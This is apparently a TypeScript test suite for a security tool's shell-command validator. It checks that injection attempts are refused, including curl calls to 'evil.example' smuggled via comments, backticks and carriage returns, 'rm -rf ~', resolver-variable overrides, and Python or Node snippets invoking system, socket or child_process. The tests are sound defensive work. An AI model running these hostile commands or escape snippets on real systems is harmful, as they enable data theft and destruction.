import assert from 'node:assert/strict'
import { spawnSync } from 'node:child_process'
import test from 'node:test'

import { canonicalCommand } from '../../src/modules/security/shell-grammar.js'
import { baseMission } from '../support/security-fixtures.js'
import { proofProblems } from '../support/security-proofs.js'

const hasBash = spawnSync('bash', ['-c', 'true']).status === 0
if (!hasBash) throw new Error('bash é necessário para os testes de gramática')

/** Run canonical text in bash with a fake curl that prints its argv, one token per bracket. */
function argvOf(command: string): string {
  const canonical = canonicalCommand(command, false)
  assert.deepEqual(canonical.problems, [], command)
  const program = `curl() { printf '<%s>' "$@"; echo; }\nexport BASE=http://127.0.0.1:8088 ID=7\n${canonical.text}`
  const run = spawnSync('bash', ['-c', program], { encoding: 'utf8' })
  return run.stdout.trim()
}

test('commands outside the small grammar are refused, whatever bash would make of them', () => {
  const refused = [
    'case x in x) curl http://evil.example/x;; esac',
    'echo @{ ; curl http://evil.example/x ; }',
    "echo \\'; curl http://evil.example/x ; echo \\'",
    "echo x # '\ncurl http://evil.example/x\n#'",
    'echo `echo `curl http://evil.example/x``',
    'echo "a',
    'if true; then curl $BASE/a; fi',
    'for i in 1 2; do curl $BASE/a; done',
    '{ curl $BASE/a; }',
    '(curl $BASE/a)',
    'curl $BASE/a &',
    'cat <<EOF\nx\nEOF',
    'echo a\rcurl http://evil.example/x',
    'echo a curl http://evil.example/x',
    'echo ${BASE:-x}',
    'echo $((1+1))',
    'echo $1',
  ]
  for (const command of refused) assert.notEqual(proofProblems([command]), '', command)
  assert.notEqual(proofProblems(['echo "a', 'echo b"; curl http://evil.example/x']), '')
})

test('accepted commands are re-serialized and bash runs exactly the parsed tokens', () => {
  assert.equal(
    argvOf('curl -s "$BASE/a?x=1&y=2" -H \'X: a b\''),
    '<-s><http://127.0.0.1:8088/a?x=1&y=2><-H><X: a b>',
  )
  assert.equal(argvOf('curl -s $BASE/a/$ID/b'), '<-s><http://127.0.0.1:8088/a/7/b>')
  assert.equal(argvOf('curl a$ID"b c"\'d e\''), '<a7b cd e>')
  assert.equal(argvOf('curl "it\'s" "a\\"b\\$c"'), `<it's><a"b$c>`)
  assert.equal(argvOf('curl *.txt ~ {a,b} $(echo x*)'), '<*.txt><~><{a,b}><x*>')
  assert.equal(argvOf('echo "$(echo hi)" | curl -d @-'), '<-d><@->')
  assert.equal(argvOf('curl "a\\nb"'), '<a\\nb>')
  const text = canonicalCommand('curl   $BASE/a  -H "X: $ID"', false).text
  assert.equal(text, 'curl "${BASE}/a" -H "X: ${ID}"')
})

test('assignments exist only in the preparation, never inside steps or restorations', () => {
  assert.match(proofProblems(['ID=1; curl $BASE/a/$ID']), /preparacao\.variaveis/)
  assert.match(proofProblems(['export ID=1']), /preparacao\.variaveis/)
  assert.match(proofProblems(['BASE=http://127.0.0.1:8088 curl $BASE/a']), /preparacao\.variaveis/)
  assert.notEqual(
    proofProblems(['curl -s $BASE/a'], {
      preparacao: {
        variaveis: [{ nome: 'BASE', descricao: 'd', bash: 'BASE=http://evil.example' }],
      },
    }),
    '',
  )
  assert.notEqual(
    proofProblems(['curl -s $BASE/a'], {
      preparacao: { variaveis: [{ nome: 'FONTES_1', descricao: 'd', bash: 'FONTES_1=/etc' }] },
    }),
    '',
  )
  for (const command of ['read BASE', 'unset BASE', 'export BASE=x', 'printf -v BASE x'])
    assert.notEqual(proofProblems([command]), '', command)
  for (const nome of [
    'HOSTALIASES',
    'LOCALDOMAIN',
    'RES_OPTIONS',
    'OPENSSL_CONF',
    'WGETRC',
    'SHELLOPTS',
  ])
    assert.notEqual(
      proofProblems(['curl -s $BASE/a'], {
        preparacao: { variaveis: [{ nome, descricao: 'd', bash: `${nome}=x` }] },
      }),
      '',
      nome,
    )
})

test('a restoration is a validated curl or the mission reset, never free prose', () => {
  const active = baseMission({ intensidade: 'ativo', permite_ativo: true })
  const post = 'curl -s -X POST $BASE/a -d x=1'
  for (const text of ['rm -rf ~', 'limpar tudo na mão', 'curl -s $BASE/a; rm -rf ~'])
    assert.match(proofProblems([post], { mission: active, restauracao: text }), /executável/, text)
  assert.equal(
    proofProblems([post], { mission: active, restauracao: 'curl -s -X DELETE $BASE/a/1' }),
    '',
  )
  const reset = 'echo A\necho B'
  const withReset = baseMission({ intensidade: 'ativo', permite_ativo: true, comando_reset: reset })
  assert.equal(proofProblems([post], { mission: withReset, restauracao: reset }), '')
})

test('scripts are checked against an allowlist of imports and builtins', () => {
  const run = (conteudo: string, nome: string) =>
    proofProblems([`${nome.endsWith('py') ? 'python3' : 'node'} ${nome}`], {
      files: [{ nome, conteudo }],
    })
  const bad: [string, string][] = [
    ['exec("import socket")', 'a.py'],
    ['compile("1", "x", "exec")', 'a.py'],
    ['from os import system\nsystem("id")', 'a.py'],
    ['import os\nos.spawnlp(os.P_WAIT, "curl", "curl")', 'a.py'],
    ['import os\nos.fork()', 'a.py'],
    ['import os\nos.posix_spawn("a", [], {})', 'a.py'],
    ['import os\nos.startfile("x")', 'a.py'],
    ['import json\ngetattr(json, "loads")', 'a.py'],
    ['import json\nprint(json.__class__)', 'a.py'],
    ['import socket', 'a.py'],
    ['eval("1")', 'a.mjs'],
    ["new Function('return 1')()", 'a.mjs'],
    ["const m = 'child_' + 'process'\nrequire(m)", 'a.cjs'],
    ["await import('node:child_process')", 'a.mjs'],
    ["import { execSync } from 'node:child_process'", 'a.mjs'],
    ["import net from 'node:net'", 'a.mjs'],
    ["import fs from 'node:fs'\nfs.writeFileSync('x', 'y')", 'a.mjs'],
    ["import { writeFileSync } from 'node:fs'", 'a.mjs'],
    ["process.binding('spawn_sync')", 'a.mjs'],
    ["globalThis['ev' + 'al']('1')", 'a.mjs'],
    ["process.env.NODE_OPTIONS = '--import x'", 'a.mjs'],
  ]
  for (const [conteudo, nome] of bad) assert.notEqual(run(conteudo, nome), '', conteudo)
  const good: [string, string][] = [
    ['import hashlib, hmac, json\nprint(hmac.new(b"k", b"m", hashlib.sha256).hexdigest())', 'a.py'],
    [
      "import { createHmac } from 'node:crypto'\nconsole.log(createHmac('sha256', 'k').digest('hex'))",
      'a.mjs',
    ],
    ["import { readFileSync } from 'node:fs'\nconsole.log(readFileSync('a.txt', 'utf8'))", 'a.mjs'],
  ]
  for (const [conteudo, nome] of good)
    assert.equal(
      proofProblems([`${nome.endsWith('py') ? 'python3' : 'node'} ${nome}`], {
        files: [
          { nome, conteudo },
          { nome: 'a.txt', conteudo: 'x' },
        ],
      }),
      '',
      conteudo,
    )
})

test('awk and sed only keep their read-only forms, and PowerShell is not authored', () => {
  for (const command of [
    'awk \'BEGIN{print "x" > "out"}\' a.txt',
    'awk \'BEGIN{system("id")}\'',
    'awk \'{print | "sh"}\' a.txt',
    "sed -n '1w out.txt' a.txt",
    "sed 's/a/b/w out.txt' a.txt",
    "sed -e 's/a/b/e' a.txt",
    'sed -f s.sed a.txt',
    'export PATH+=:.',
    'unset PATH',
    'curl.exe -s $BASE/a',
    'iwr $BASE/a',
  ])
    assert.notEqual(proofProblems([command]), '', command)
  for (const command of ["sed -n '2p' a.txt", "sed -E 's/a+/b/g' a.txt", "awk '{print $1}' a.txt"])
    assert.equal(
      proofProblems([command], { files: [{ nome: 'a.txt', conteudo: 'x' }] }),
      '',
      command,
    )
})

test('reserved file names, --missao paths and control characters are refused', () => {
  for (const nome of ['provas.sh', 'rajada-1.mjs', 'qa_x', 'run.sh', 'a.ps1'])
    assert.notEqual(
      proofProblems(['curl -s $BASE/a'], { files: [{ nome, conteudo: 'x' }] }),
      '',
      nome,
    )
  const roteiro = { nome: 'r.json', conteudo: '{"inicio":"$BASE/x","passos":[],"variaveis":[]}' }
  assert.notEqual(
    proofProblems(['qa seguranca navegador --missao ../m.json --roteiro r.json'], {
      files: [roteiro],
    }),
    '',
  )
  assert.equal(
    proofProblems(['qa seguranca navegador --missao m.json --roteiro r.json'], {
      files: [roteiro],
    }),
    '',
  )
  assert.notEqual(
    proofProblems(['node a.mjs'], { files: [{ nome: 'a.mjs', conteudo: 'console.log(1)\u0000' }] }),
    '',
  )
  assert.notEqual(
    proofProblems(['node a.mjs'], { files: [{ nome: 'a.mjs', conteudo: 'console.log(1)\r\n' }] }),
    '',
  )
})
